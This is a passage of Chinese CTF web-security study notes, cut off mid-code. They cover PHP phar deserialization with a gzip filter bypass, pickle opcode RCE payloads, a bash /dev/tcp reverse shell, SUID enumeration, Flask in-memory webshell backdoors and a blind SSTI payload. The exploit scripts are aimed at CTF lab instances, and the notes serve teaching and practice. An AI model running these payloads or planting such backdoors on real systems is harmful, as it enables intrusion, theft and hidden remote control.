			$('.search').click(function(){
				$('.result').children().remove();
				$('.result').text('');
				var content = $('.box').val();
				console.log(content);
				$.ajax({
					type: "GET",
					// dataType: "text",
					contentType: "application/x-www-form-urlencoded",
					url: "./file.php",
					cache: false,
					data: "f="+content,
					success: function(result) {
						$('.result').append(result);
					},
					error: function() {
						$('.result').text('error!!');
					}
				});
			})
			$('.find').click(function(){
				$('.find').addClass('active');
				$('.time').addClass('sun');
				$('.back').addClass('AM');
				$('.mountain>div').addClass('light');
				$('.cloud').addClass('light');
				$('.star').removeClass('light');
				$('.upload').removeClass('active');
				$('.search-box').removeClass('cover');
				$('#upload').addClass('cover');
				$('.result').text('');
			})
			$('.upload').click(function(){
				$('.find').removeClass('active');
				$('.upload').addClass('active');
				$('.time').removeClass('sun');
				$('.back').removeClass('AM');
				$('.mountain>div').removeClass('light');
				$('.cloud').removeClass('light');
				$('.star').addClass('light');
				$('.search-box').addClass('cover');
				$('#upload').removeClass('cover');
				$('.result').text('');
				$('.box').val('');
			})
		</script>
	</body>
</html>
```

**class.php**

```php
<?php
    class Upload {
        public $f;
        public $fname;
        public $fsize;
        function __construct(){
            $this->f = $_FILES;
        }
        function savefile() {
            $fname = md5($this->f["file"]["name"]).".png";
            if(file_exists('./upload/'.$fname)) {
                @unlink('./upload/'.$fname);
            }
            move_uploaded_file($this->f["file"]["tmp_name"],"upload/" . $fname);
            echo "upload success! :D";
        }
        function __toString(){
            $cont = $this->fname;
            $size = $this->fsize;
            echo $cont->$size;
            return 'this_is_upload';
        }
        function uploadfile() {
            if($this->file_check()) {
                $this->savefile();
            }
        }
        function file_check() {
            $allowed_types = array("png");
            $temp = explode(".",$this->f["file"]["name"]);
            $extension = end($temp);
            if(empty($extension)) {
                echo "what are you uploaded? :0";
                return false;
            }
            else{
                if(in_array($extension,$allowed_types)) {
                    $filter = '/<\?php|php|exec|passthru|popen|proc_open|shell_exec|system|phpinfo|assert|chroot|getcwd|scandir|delete|rmdir|rename|chgrp|chmod|chown|copy|mkdir|file|file_get_contents|fputs|fwrite|dir/i';
                    $f = file_get_contents($this->f["file"]["tmp_name"]);
                    if(preg_match_all($filter,$f)){
                        echo 'what are you doing!! :C';
                        return false;
                    }
                    return true;
                }
                else {
                    echo 'png onlyyy! XP';
                    return false;
                }
            }
        }
    }
    class Show{
        public $source;
        public function __construct($fname)
        {
            $this->source = $fname;
        }
        public function show()
        {
            if(preg_match('/http|https|file:|php:|gopher|dict|\.\./i',$this->source)) {
                die('illegal fname :P');
            } else {
                echo file_get_contents($this->source);
                $src = "data:jpg;base64,".base64_encode(file_get_contents($this->source));
                echo "<img src={$src} />";
            }

        }
        function __get($name)
        {
            $this->ok($name);
        }
        public function __call($name, $arguments)
        {
            if(end($arguments)=='phpinfo'){
                phpinfo();
            }else{
                $this->backdoor(end($arguments));
            }
            return $name;
        }
        public function backdoor($door){
            include($door);
            echo "hacked!!";
        }
        public function __wakeup()
        {
            if(preg_match("/http|https|file:|gopher|dict|\.\./i", $this->source)) {
                die("illegal fname XD");
            }
        }
    }
    class Test{
        public $str;
        public function __construct(){
            $this->str="It's works";
        }
        public function __destruct()
        {
            echo $this->str;
        }
    }
?>
```

**upload.php**

```php
<?php
    error_reporting(0);
    session_start();
    require_once('class.php');
    $upload = new Upload();
    $upload->uploadfile();
?>
```

**file.php**

```php
<?php
    error_reporting(0);
    session_start();
    require_once('class.php');
    $filename = $_GET['f'];
    $show = new Show($filename);
    $show->show();
?>
```

逻辑链：

```
Test.__destruct -> Upload.__toString -> Show.__get -> Show.__call -> Show.backdoor()
```

show()处可以触发phar反序列化，并且gzip压缩后能绕过对内容的检测

```php
<?php
class Upload {
    public $f;
    public $fname;
    public $fsize;
}
class Show{
    public $source;
}
class Test{
    public $str;
}

$t = new Test();
$t->str = new Upload();
$t->str->fname = new Show('suibian');
$t->str->fsize = '/flag';

$phar = new Phar('poc.phar');
$phar->stopBuffering();
$phar->setStub('GIF89a' . '<?php __HALT_COMPILER();?>');
$phar->addFromString('test.txt', 'test');
$phar->setMetadata($t);
$phar->stopBuffering();
?>
```

压缩：

```python
import gzip

with open('poc.phar', 'rb') as file:
    f = file.read()

newf = gzip.compress(f)
with open('poc.png', 'wb') as file:
    file.write(newf)

    #对phar文件进行压缩
```

然后上传文件，再看到：

```php
function savefile() {
            $fname = md5($this->f["file"]["name"]).".png";
            if(file_exists('./upload/'.$fname)) {
                @unlink('./upload/'.$fname);
            }
            move_uploaded_file($this->f["file"]["tmp_name"],"upload/" . $fname);
            echo "upload success! :D";
        }
```

将上传后的文件名MD5加密，我们也可以用php来加密我们的文件名：

```php
<?php
echo md5("poc.png");
//23f1a0f70f076b42b5b49f24ee28f696
?>
```

然后访问`/file.php?f=phar://upload/23f1a0f70f076b42b5b49f24ee28f696.png&_=1713073174353`即可

[1zweb](https://www.nssctf.cn/problem/2484)

Exp：

```php
<?php
class LoveNss{
    public $ljt="Misc";
    public $dky="Re";
    public $cmd="system('cat /flag');";
}

$a = new LoveNss();

$phar = new Phar("phar.phar");
$phar->startBuffering();
$phar->setStub("<?php __HALT_COMPILER(); ?>"); //设置stub
$phar->setMetadata($a); //自定义的meta-data
$phar->addFromString("test.txt", "test"); //添加要压缩的文件
//签名自动计算,默认是SHA1
$phar->stopBuffering();
?>
```

修复签名:(修改了类型数量)

```python
from hashlib import sha256
with open('phar.phar', 'rb') as file:
    f = file.read()
s = f[:-28] # 获取要签名的数据
h = f[-8:] # 获取签名类型和GBMB标识
newf = s + sha256(s).digest() + h # 数据 + 签名 + (类型 + GBMB)
with open('newtest.phar', 'wb') as file:
    file.write(newf) # 写入新文件
```

kali自带gzip压缩后更改为白名单后缀上传

访问`phar://upload/3.png`

---

### Pickle反序列化

[pickle反序列化漏洞基础知识与绕过简析-先知社区](https://xz.aliyun.com/news/13498)

[CTF题型 Python中pickle反序列化进阶利用&amp；例题&amp；opache绕过_python pickle ctf-CSDN博客](https://blog.csdn.net/2401_86640358/article/details/141905074)

[pickle反序列化初探-先知社区](https://xz.aliyun.com/news/7032)

[CTF-python pickle反序列化 - sijidou - 博客园](https://www.cnblogs.com/sijidou/p/16305695.html)

#### 简介

pickle是Python的一个库,可以对一个对象进行序列化和反序列化操作.其中 `__reduce__` 魔法函数会在一个对象被反序列化时自动执行,我们可以通过在 `__reduce__` 魔法函数内植入恶意代码的方式进行任意命令执行.通常会利用到Python的反弹shell

#### 前置知识

##### python对象

在python中,对象的概念十分广泛.

> 对象是数据和功能的结合体。Python是一种面向对象编程语言，它使用对象来组织代码和数据。在Python中，几乎所有的东西都是对象，包括整数、浮点数、列表、元组、字典、函数、类等。

一个Python对象通常包含以下部分：

1. **身份（Identity）**：每个对象都有一个唯一的身份标识，通常是它的内存地址。可以使用内建函数`id()`来获取对象的身份
2. **类型（Type）**：对象属于某种类型，比如整数、浮点数、字符串、列表等。可以使用内建函数`type()`来获取对象的类型
3. **值（Value）**：对象所持有的数据。不同类型的对象有不同的值。例如，整数对象的值是整数值，字符串对象的值是字符序列
4. **属性（Attributes）**：对象可以有零个或多个属性，这些属性是附加到对象上的数据。属性通常用于存储对象的状态信息
5. **方法（Methods）**：对象可以有零个或多个方法，方法是附加到对象上的函数。这些方法定义了对象可以执行的操作

##### Python面向对象

python是一门面向对象的语言.也正因为python面向对象的特性,使得我们有更加丰富的选择进行绕过

在Python中,面向对象的思想和php是一致的,只是定义类的代码,调用类函数和类属性的方式和php不同

python中用`.`调用实例的属性和方法

python中存在类属性和实例属性,实例属性只对一个实例生效,类属性对一个类生效.定义实例属性的方法是用`__init__`魔术方法.调用类属性的方法是`类名.变量名`或者`self.__class__.变量名`

同样地,python的面向对象也有私有属性,私有方法,类的继承等

##### 关于序列化和反序列化的函数

1. `pickle.dump()`
2. `pickle.load()`
3. `pickle.dumps()`
4. `pickle.loads()`

**p = pickle.loads(urllib.unquote(become))**

```
urllib.unquote:将存入的字典参数编码为URL查询字符串，即转换成以key1 = value1 & key2 = value2的形式
```

**pickle.loads(bytes_object)**

```
从字节对象中读取被封装的对象
```

**pickle.dump(obj, file, [,protocol])**

```
函数的功能：将obj对象序列化存入已经打开的file中
参数：
obj：想要序列化的obj对象
file:文件名称
protocol：序列化使用的协议。如果该项省略，则默认为0。如果为负值或HIGHEST_PROTOCOL，则使用最高的协议版本
```

**pickle.load(file)**

```
函数的功能：将file中的对象序列化读出
参数：
file：文件名称
```

**pickle.dumps(obj[, protocol])**

```
函数的功能：将obj对象序列化为string形式，而不是存入文件中。
参数：
obj：想要序列化的obj对象
protocal：如果该项省略，则默认为0。如果为负值或HIGHEST_PROTOCOL，则使用最高的协议版本
```

**pickle.loads(string)**

```
函数的功能：从string中读出序列化前的obj对象
参数：
string：文件名称
【注】 dump() 与 load() 相比 dumps() 和 loads() 还有另一种能力：dump()函数能一个接着一个地将几个对象序列化存储到同一个文件中，随后调用load()来以同样的顺序反序列化读出这些对象。而在__reduce__方法里面我们就进行读取flag.txt文件，并将该类序列化之后进行URL编码
```

##### python魔术方法

和php类似,python魔术方法也会在一些特定情况下被自动调用.我们尤其要注意的是 `__reduce__` 魔术方法,这会在反序列化过程开始时被调用,所以我们可以序列化一个`__reduce__`魔术方法中有系统命令的实例并且让服务器将它反序列化,从而达到任意命令执行的效果

除此之外还有很多魔术方法.例如初始化函数`__init__`和构造函数`__new__`.和php类似,python中也有魔法属性.例如`__doc__`,`__name__`,`__class__`,`__base__`等

`pickle.loads()`会在反序列化一个实例时自动引入没有引入的库

构造方法`__new__`

- 在实例化一个类时自动被调用,是类的构造方法
- 可以通过重写`__new__`自定义类的实例化过程

初始化方法`__init__`

- 在`__new__`方法之后被调用,主要负责定义类的属性,以初始化实例

析构方法`__del__`

- 在实例将被销毁时调用
- 只在实例的所有调用结束后才会被调用

```
__getattr__
```

- 获取不存在的对象属性时被触发
- 存在返回值

```
__setattr__
```

- 设置对象成员值的时候触发
- 传入一个self,一个要设置的属性名称,一个属性的值

```
__repr__
```

- 在实例被传入`repr()`时被调用
- 必须返回字符串

```
__call__
```

- 把对象当作函数调用时触发

```
__len__
```

- 被传入`len()`时调用
- 返回一个整型

```
__str__
```

- 被`str()`,`format()`,`print()`调用时调用,返回一个字符串

##### 栈

栈是一种存储数据的结构.栈有压栈和弹栈两种操作

可以把栈看做一个弹夹,先进栈的数据后出栈,压栈就像压子弹,弹栈就像弹子弹

##### 什么是PVM

pickle是一种栈语言,它由一串串opcode（指令集）组成.该语言的解析是依靠Pickle Virtual Machine （PVM）进行的

为什么要学习pickle?

> pickle实际上可以看作一种**独立的语言**，通过对`opcode`的编写可以进行Python代码执行、覆盖变量等操作。直接编写的`opcode`灵活性比使用pickle序列化生成的代码更高，并且有的代码不能通过pickle序列化得到（pickle解析能力大于pickle生成能力）。

PVM由以下三部分组成

- 指令处理器：从流中读取 `opcode` 和参数，并对其进行解释处理。重复这个动作，直到遇到 . 这个结束符后停止。 最终留在栈顶的值将被作为反序列化对象返回
- stack：由 Python 的 **`list`** 实现，被用来临时存储数据、参数以及对象
- memo：由 Python 的 **`dict`** 实现，为 PVM 的整个生命周期提供存储

#### 语法

| 操作码 | 描述 | 具体写法 | 栈上的变化 | memo 上的变化 |
| --- | --- | --- | --- | --- |
| `c` | 获取一个全局对象或导入一个模块 | `c[module]n[instance]n` | 获得的对象入栈 | 无 |
| `o` | 寻找栈中的上一个 MARK，以之间的第一个数据（必须为函数）为 callable，第二个到第 n 个数据为参数，执行该函数（或实例化一个对象） | `o` | 这个过程中涉及到的数据都出栈，函数的返回值（或生成的对象）入栈 | 无 |
| `i` | 相当于 `c` 和 `o` 的组合，先获取一个全局函数，然后寻找栈中的上一个 MARK，并组合之间的数据为元组，以该元组为参数执行全局函数（或实例化一个对象） | `i[module]n[callable]n` | 这个过程中涉及到的数据都出栈，函数返回值（或生成的对象）入栈 | 无 |
| `N` | 实例化一个 None | `N` | 获得的对象入栈 | 无 |
| `S` | 实例化一个字符串对象 | `S'xxx'n`（也可以使用双引号、`’` 等 Python 字符串形式） | 获得的对象入栈 | 无 |
| `V` | 实例化一个 UNICODE 字符串对象 | `Vxxxn` | 获得的对象入栈 | 无 |
| `I` | 实例化一个 int 对象 | `Ixxxn` | 获得的对象入栈 | 无 |
| `F` | 实例化一个 float 对象 | `Fx.xn` | 获得的对象入栈 | 无 |
| `R` | 选择栈上的第一个对象作为函数、第二个对象作为参数（第二个对象必须为元组），然后调用该函数 | `R` | 函数和参数出栈，函数的返回值入栈 | 无 |
| `.` | 程序结束，栈顶的一个元素作为 `pickle.loads()` 的返回值 | `.` | 无 | 无 |
| `(` | 向栈中压入一个 MARK 标记 | `(` | MARK 标记入栈 | 无 |
| `t` | 寻找栈中的上一个 MARK，并组合之间的数据为元组 | `t` | MARK 标记以及被组合的数据出栈，获得的对象入栈 | 无 |
| `)` | 向栈中直接压入一个空元组 | `)` | 空元组入栈 | 无 |
| `l` | 寻找栈中的上一个 MARK，并组合之间的数据为列表 | `l` | MARK 标记以及被组合的数据出栈，获得的对象入栈 | 无 |
| `\]` | 向栈中直接压入一个空列表 | `\]` | 空列表入栈 | 无 |
| `d` | 寻找栈中的上一个 MARK，并组合之间的数据为字典（数据必须有偶数个，即呈 key-value 对） | `d` | MARK 标记以及被组合的数据出栈，获得的对象入栈 | 无 |
| `}` | 向栈中直接压入一个空字典 | `}` | 空字典入栈 | 无 |
| `p` | 将栈顶对象储存至 memo_n | `pnn` | 无 | 对象被储存 |
| `g` | 将 memo_n 的对象压栈 | `gnn` | 对象被压栈 | 无 |
| `0` | 丢弃栈顶对象 | `0` | 栈顶对象被丢弃 | 无 |
| `b` | 使用栈中的第一个元素（储存多个属性名：属性值的字典）对第二个元素（对象实例）进行属性设置 | `b` | 栈上第一个元素出栈 | 无 |

**例如：**

```python
payload = b'''(cos
system
S'cat /f* > /tmp/a'
o.'''
```

**解释：**

1. `(`：向栈中压入一个 MARK 标记
2. `cos`：导入 `os` 模块
3. `system`：获取 `os.system` 函数并压栈
4. `S'cat /f* > /tmp/a'`：将字符串 `'cat /f* > /tmp/a'` 压栈
5. `o.`：寻找栈中的上一个 MARK，以之间的第一个数据（`os.system` 函数）为 callable，第二个数据（字符串）为参数，执行该函数。`.` 表示程序结束，栈顶的一个元素作为 `pickle.loads()` 的返回值

**1：栈的初始状态**

```
栈底
└── MARK (由 '(' 操作码压入)
```

**2：导入 `os` 模块**

```
栈底
└── MARK
    └── os模块 (由 'cos' 操作码压入)
```

**3：获取 `os.system` 函数**

```
栈底
└── MARK
    └── os模块
        └── os.system函数 (由 'system' 操作码压入)
```

**4：压入命令字符串**

```
栈底
└── MARK
    └── os模块
        └── os.system函数
            └── 'cat /f* > /tmp/a'字符串 (由 'S' 操作码压入)
```

**5：调用 `os.system` 函数**

```
栈底
└── MARK
    └── os模块
        └── os.system函数
            └── 'cat /f* > /tmp/a'字符串
```

执行 `o` 操作码后，`os.system` 函数被调用，参数为 `'cat /f* > /tmp/a'`。栈中的 `MARK`、`os模块`、`os.system函数` 和命令字符串都被弹出，函数的返回值（如果有的话）会被压入栈

**6：结束序列化**

```
栈底
└── 函数返回值 (假设为 None)
```

执行 `.` 操作码后，序列化过程结束，栈顶的值（None）作为 `pickle.loads()` 的返回值

也可以使用以下代码片段来生成Pickle序列化：

```python
import pickle

class Payload:
    def __reduce__(self):
        import os
        return (os.system, ('cat /f* > /tmp/a',))

payload = Payload()
serialized_payload = pickle.dumps(payload)
print(serialized_payload)
```

![](./images/36.webp)

也可以将Pickle的代码变得可读起来（并非好读）：

```python
import pickletools

opcode = b'''c__main__
miHoYo
(S'miHoYo'
S'Honkai StarRail'
db.'''

pickletools.dis(opcode)
```

**`db.`**:

- `d` 操作码：从栈中弹出键值对（`'secret'` 和 `'Hack!!!'`），构建一个字典 `{'secret': 'Hack!!!'}`，并将其压入栈
- `b` 操作码：弹出栈顶的字典和前面的对象（假设是通过 `c__main__` 导入的 `secret` 对象），将字典中的属性绑定到对象上。即为 `secret` 对象添加一个属性 `'secret'`，其值为 `'Hack!!!'`
- `.` 操作码：结束反序列化过程

#### 利用

##### 覆盖变量

**比如：**

```python
import pickletools
import pickle

class miHoYo:
    def __init__(self,name):
        self.name = name

m = miHoYo("Genshin Impact")

print(m.name)

opcode = b'''c__main__
m
(S'name'
S'Honkai StarRail'
db.'''

pickle.loads(opcode)
print(m.name)

#pickletools.dis(opcode)
```

![](./images/37.webp)

输出星穹铁道即代表成功覆盖了变量

```
opcode=b"""c__main__
m#向栈中压入被实例化的m
(S'name'#压入一个MARK,再压入一个'name'字符串
S'Honkai StarRail'#压入一个ghd
db."""
#d操作符弹出'name'和ghd,压入一个字典{name:Honkai StarRail}
#b操作符弹出字典,并用字典中的键值对{name:Honkai StarRail}给s赋值(相当于执行了s的__init__),完成了篡改
```

##### RCE

相关的就是 `c`,`R`,`o`,`i`,`b`这几个操作符

与函数执行相关的opcode有三个： `R` 、 `i` 、 `o` ，所以我们可以从三个方向进行构造：

`R` ：（`R` 操作符用于构建对象）

```
b'''cos
system
(S'whoami'
tR.'''
```

`tR`：其中 `t` 表示元组（tuple），`R` 表示调用 `os.system` 函数，并将字符串 `'whoami'` 作为参数传递给它

```python
cos
system #用c操作符引入os.system,也就是把os.system压入栈
(S'ls' #先把MARK压入栈,再把ls压入栈
tR. #t操作符把ls出栈,元组(ls)入栈
    #R操作符把元组作为os.system的参数传入并执行
<=> __import__('os').system(*('ls',))
```

`i` ：

```
b'''(S'whoami'
ios
system
.'''
```

`i`像是`o`和`c`的结合,先获取一个全局函数，然后寻找栈中的上一个MARK，并组合之间的数据为元组，以该元组为参数执行全局函数（或实例化一个对象）

`o` ：

```
b'''(cos
system
S'whoami'
o.'''
```

##### 实例化对象

```python
import pickle
class Student:
    def __init__(self, name, age):
        self.name = name
        self.age = age

data=b'''c__main__
Student
(S'XiaoMing'
S"20"
tR.'''

a=pickle.loads(data)
print(a.name,a.age)

#miHoYo 114514
```

#### 例题

**CISCN2019 华北赛区 ikun**

[BUUCTF在线评测](https://buuoj.cn/challenges#[CISCN2019 华北赛区 Day1 Web2]ikun)

要买到lv6，然而当前页面上没有lv6，就循环爆破出有 `lv6.png` 的页面

```python
import requests
url="http://3ecc60d7-c14f-4805-9476-71bcd91747c8.node3.buuoj.cn/shop?page="

for i in range(0,2000):
    # print(i)
    r=requests.get( url + str(i) )
    if 'lv6.png' in r.text:
        print (i)
        break
```

发现之后抓包改折扣，购买完之后发现只允许admin访问，然后看到使用了JWT

爆破key，发现密码是 `1Kun`

username改成admin后构造再访问，然后给了代码审计，发现用了pickle.loads()，直接打pickle反序列化即可

```python
import pickle
from urllib.parse import quote

class payload(object):
    def __reduce__(self):
        return (eval, ("open('/flag.txt','r').read()",))

a = pickle.dumps(payload())
a = quote(a)
print(a)
```

**DASCTF2024 const_python**

[BUUCTF在线评测](https://buuoj.cn/challenges#[DASCTF 2024最后一战｜寒夜破晓，冬至终章]const_python)

```py
import builtins
import io
import sys
import uuid
from flask import Flask, request,jsonify,session
import pickle
import base64

app = Flask(__name__)

app.config['SECRET_KEY'] = str(uuid.uuid4()).replace("-", "")

class User:
    def __init__(self, username, password, auth='ctfer'):
        self.username = username
        self.password = password
        self.auth = auth

password = str(uuid.uuid4()).replace("-", "")
Admin = User('admin', password,"admin")

@app.route('/')
def index():
    return "Welcome to my application"

@app.route('/login', methods=['GET', 'POST'])
def post_login():
    if request.method == 'POST':

        username = request.form['username']
        password = request.form['password']

        if username == 'admin' :
            if password == admin.password:
                session['username'] = "admin"
                return "Welcome Admin"
            else:
                return "Invalid Credentials"
        else:
            session['username'] = username

    return '''
        <form method="post">
        <!-- /src may help you>
            Username: <input type="text" name="username"><br>
            Password: <input type="password" name="password"><br>
            <input type="submit" value="Login">
        </form>
    '''

@app.route('/ppicklee', methods=['POST'])
def ppicklee():
    data = request.form['data']

    sys.modules['os'] = "not allowed"
    sys.modules['sys'] = "not allowed"
    try:

        pickle_data = base64.b64decode(data)
        for i in {"os", "system", "eval", 'setstate', "globals", 'exec', '__builtins__', 'template', 'render', '\\',
                 'compile', 'requests', 'exit',  'pickle',"class","mro","flask","sys","base","init","config","session"}:
            if i.encode() in pickle_data:
                return i+" waf !!!!!!!"

        pickle.loads(pickle_data)
        return "success pickle"
    except Exception as e:
        return "fail pickle"

@app.route('/admin', methods=['POST'])
def admin():
    username = session['username']
    if username != "admin":
        return jsonify({"message": 'You are not admin!'})
    return "Welcome Admin"

@app.route('/src')
def src():
    return  open("app.py", "r",encoding="utf-8").read()

if __name__ == '__main__':
    app.run(host='0.0.0.0', debug=False, port=5000)
```

这里的eval被过滤了，所以可以使用 `subprocess.run` 来替代，但与 `eval` 不同的是， 这里return后的形式不一样

EXP：

```py
import pickle
import base64
import requests
import subprocess

class rce:
    def __reduce__(self):
        return (subprocess.run, (['bash', '-c', 'cat /flag > app.py'],))

data1 = pickle.dumps(rce())

data_base64 = base64.b64encode(data1).decode('utf-8')

data = {'data': data_base64}

URL = "http://d0ee1012-44d0-4882-83f1-c315528c4cf0.node5.buuoj.cn:81/ppicklee"

URL2 = "http://d0ee1012-44d0-4882-83f1-c315528c4cf0.node5.buuoj.cn:81/src"

res = requests.post(url=URL, data=data)

print(res.text)

res1 = requests.get(url=URL2)

print(res1.text)

#success pickle
#flag{a3bc9759-a7e8-4a27-a46a-e7ff8ddf808f}
```

---

## 反弹shell

<https://www.bilibili.com/video/BV1K274zmEur/?spm_id_from=333.1387.homepage.video_card.click>

![](./images/38.webp)

![](./images/39.webp)

![](./images/40.webp)

![](./images/41.webp)

`nc -lvp 9999`

nc是netcat的简写，可实现任意TCP/UDP端口的侦听，nc可以作为server以TCP或UDP方式侦听指定端口！

```
-l 监听模式，用于入站连接
-v 详细输出--用两个-v可得到更详细的内容
-p port 本地端口号
```

`bash -i >& /dev/tcp/192.168.239.128/9999 0>&1`

bash -i代表在本地打开一个bash

> &后面跟上/dev/tcp/ip/port这个文件代表将标准输出和标准错误输出重定向到这个文件，也就是传递到远程vps
> /dev/tcp/是Linux中的一个特殊设备,打开这个文件就相当于发出了一个socket调用，建立一个socket连接
> 远程vps开启对应的端口去监听，就会接收到这个bash的标准输出和标准错误输出
>
> ————————————————

- 当>&后面接文件时，表示将标准输出和标准错误输出重定向至文件。 当>&后面接文件描述符时，表示将前面的文件描述符重定向至后面的文件描述符
- 在/dev/tcp/ip/port后面加上0>&1，代表将标准输入重定向到标准输出，这里的标准输出已经重定向到了/dev/tcp/ip/port这个文件，也就是远程，那么标准输入也就重定向到了远程，这样的话就可以直接在远程输入了
  那么，0>&2也是可以的，代表将标准输入重定向到标准错误输出，而标准错误输出重定向到了/dev/tcp/ip/port这个文件，也就是远程，那么标准输入也就重定向到了远程

## SUID提权

```bash
find / -user root -perm -4000 -print 2>/dev/null
find / -perm -u=s -type f 2>/dev/null
find / -user root -perm -4000 -exec ls -ldb {} \;
```

什么是SUID？

Linux下文件权限分为 r4 w2 x1分别对应可读，可写，可执行

- 当 SUID 位被设置在一个可执行文件上时，该文件在执行期间，进程的有效用户 ID（EUID）会被设置为该文件所有者的用户 ID。例如，一个属于 root 用户的文件，如果设置了 SUID 位，当普通用户执行这个文件时，这个执行进程的 EUID 就是 root
- 有效用户 ID 决定了进程在执行过程中对系统资源访问的权限。这就意味着，如果一个程序需要更高权限（通常是 root 权限）才能完成某些特定的操作，通过设置 SUID 位，普通用户在运行这个程序时也能临时获得该程序所有者的权限来执行这些操作

root权限一般是3位，就比如说是什么644（所属者-所属组-other）

而sudo的权限可以是4位比如7644

然后就是SUID文件只作用于二进制文件

## 内存马

[深入浅出内存马（一） - 风炫安全 - 博客园](https://www.cnblogs.com/fxsec/p/15000570.html)

[新版FLASK下python内存马的研究 - gxngxngxn - 博客园](https://www.cnblogs.com/gxngxngxn/p/18181936)

[flask不出网回显方式 - Longlone’s Blog](https://longlone.top/安全/安全研究/flask不出网回显方式/)

[Python Flask内存马的另辟途径-先知社区](https://xz.aliyun.com/news/13858)

### 什么是内存马

**内存马，即无文件型WebShell**，常规Webshell比如一句话木马，都是通过将文件传入靶机里，然后可以通过蚁剑等webshell工具来连接，从而可以访问内部的文件，但是直接传个文件未免有点过于明目张胆了，很容易被查杀，所以这就有了一个新的上传WebShell的方式：内存马，通过在网站中注册一个新的路由，通过新的路由来进行攻击

### 原理

（Java也没学，那我先放着）

### Flask下应用

#### Debug模式下利用报错

Flask如果开启`debug=True`模式的话，如果报错了就会显示详细信息，如果题目在eval之后没有回显，可以利用手动控制报错的方式来让命令回显到报错页面上

```python
exec("raise Exception(__import__('os').popen('whoami').read())")
```

#### 非Debug模式下利用

sys.modules是一个全局字典，该字典是python启动后就加载在内存中。每当程序员导入新的模块，sys.modules都将记录这些模块。字典sys.modules对于加载模块起到了缓冲的作用。当某个模块第一次导入，字典sys.modules将自动记录该模块。当第二次再导入该模块时，python会直接到字典中查找，从而加快了程序运行的速度

老方法是，利用`add_url_rule`来创建后门路由

```python
import sys
import os
sys.modules['__main__'].__dict__['app'].add_url_rule('/shell','shell',lambda :os.popen('dir').read())
```

但是在新版本Flask中，通过`add_url_rule`来创建路由的方法已经不再适用，取而代之的是`before_request`和`after_request`

先来看`before_request`，通过跟进`app.before_request`可以发现，`before_request`调用了`self.before_request_funcs.setdefault(None, []).append(f)`

![](./images/42.webp)

可以发现，f是可以自定义的，所以如果我们给f传入一个匿名函数，是不是就可以调用了呢

```python
lambda:__import__('os').popen('whoami').read()
```

这样每次发起请求前，就可以触发这个匿名函数了，结合老版本的payload，可以写出新版的payload：

```python
eval("__import__('sys').modules['__main__'].__dict__['app'].before_requests_funcs.setdefault(None, []).append(lambda:__import__('os').popen('whoami').read())")
```

好了，现在知道了`before_request`的使用方法，再来看`after_request`就很简单了，同样是跟进，能发现：

![](./images/43.webp)

从这里的`The function is called with the response object, and must return a response object`可以知道，这里的 f 需要接收一个response对象，同时返回一个response对象

但我们仅通过lambad无法对原始传进来的response进行修改后再返回，所以需要重新生成一个response对象，然后再返回这个response，对应payload可以为：

```python
app.after_request_funcs.setdefault(None, []).append(lambda resp: CmdResp if request.args.get('cmd') and exec('global CmdResp;CmdResp=make_response(os.popen(request.args.get(\'cmd\')).read())')==None else resp)
```

如果没有导入包的情况，就用：

```python
{{url_for.__globals__['__builtins__']['eval']("app.after_request_funcs.setdefault(None, []).append(lambda resp: CmdResp if request.args.get('cmd') and exec(\"global CmdResp;CmdResp=__import__(\'flask\').make_response(__import__(\'os\').popen(request.args.get(\'cmd\')).read())\")==None else resp)",{'request':url_for.__globals__['request'],'app':url_for.__globals__['current_app']})}}
```

这点在下面的无回显SSTI中有所体现

接下来是`errorhandler`，`errorhandler`在当Http的404页面不存在的时候被调用，结合直接在Debug模式下通过控制404页面获得回显的方法，是不是嗅到了一丝内存马的味道，以下是基本利用方法：

```python
from flask import Flask

app = Flask(__name__)

@app.route('/')
def index():
    return 'Hello, World!'

@app.errorhandler(404)
def error(e):
    print('404')
    print(e)
    return '404 Not Found'

if __name__ == '__main__':
    app.run()
```

![](./images/44.webp)

还是老样子，跟进试试

![](./images/45.webp)

![](./images/46.webp)

![](./images/47.webp)

可以看到，`exc_class`和`code`这两个变量，通过分析代码可知，`code`就是404，`exc_class`是一个对象，`f`就是返回值，然后又可以看到`exc_class`和`code`是通过`_get_exc_class_and_code`来获取的，而`exc_class`直接从异常中取得，不太好构造，那就可以尝试构造`code`和`f`

```python
exec("global exc_class;global code;exc_class, code = app._get_exc_class_and_code(404);app.error_handler_spec[None][code][exc_class] = lambda a:__import__('os').popen(request.args.get('cmd')).read()")
```

访问不存在的路径触发即可

附带Pickle代码：

```python
import os
import pickle
import base64
class A():
    def __reduce__(self):
        return (exec,("global exc_class;global code;exc_class, code = app._get_exc_class_and_code(404);app.error_handler_spec[None][code][exc_class] = lambda a:__import__('os').popen(request.args.get('cmd')).read()",))

a = A()
b = pickle.dumps(a)
print(base64.b64encode(b))
```

### 无回显SSTI

[MoeCTF](https://ctf.xidian.edu.cn/training/22?challenge=943) **第二十二章 血海核心·千年手段**

![](./images/48.webp)

他执行完之后这个返回值没有用到

![](./images/49.webp)

最终返回的是这个login_msg

![](./images/50.webp)

login_msg的内容是这个，所以是原样输出了，可以理解成这里是个盲ssti，没有回显的

<https://blog.csdn.net/2301_80552914/article/details/144565609?sharetype=blog&shareId=144565609&sharerefer=APP>

```python
?username={{url_for.__globals__['__builtins__']['eval']("app.after_request_funcs.setdefault(None, []).append(lambda resp: CmdResp if request.args.get('cmd') and exec(\"global CmdResp;CmdResp=__import__(\'flask\').make_response(__import__(\'os\').popen(request.args.get(\'cmd\')).read())\")==None else resp)",{'request':url_for.__globals__['request'],'app':url_for.__globals__['current_app']})}}&password=1&cmd=ls /
```

![](./images/51.webp)

后面就是提权问题了，可以看到/bin下有一个rev.c文件

查看后可以发现只需要

```bash
/bin/rev --HDdss /flag
```

## 原型链污染

### 原理

[xz.aliyun.com/news/12518](https://xz.aliyun.com/news/12518)

[Python原型链污染从基础到深入 - Rycarls little blog](https://rycarl.cn/index.php/2025/04/28/python原型链污染从基础到深入/)

[Python原型链污染变体(prototype-pollution-in-python) - Article_kelp - 博客园](https://www.cnblogs.com/Article-kelp/p/17068716.html)

#### Python原型链污染

Python则是对类属性值的污染，且只能对类的属性来进行污染不能够污染类的方法

- **原型继承特性**
  Python中每个对象通过`__class__`属性指向其所属类，类通过`__base__`属性指向父类。当访问对象属性时，若当前对象/类中未定义，会沿原型链向上查找
- **污染条件**
  需要存在递归合并函数（如`merge`）且未对特殊属性过滤

来看一段代码：(很典型的原型链污染标志)

```python
def merge(src, dst):
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
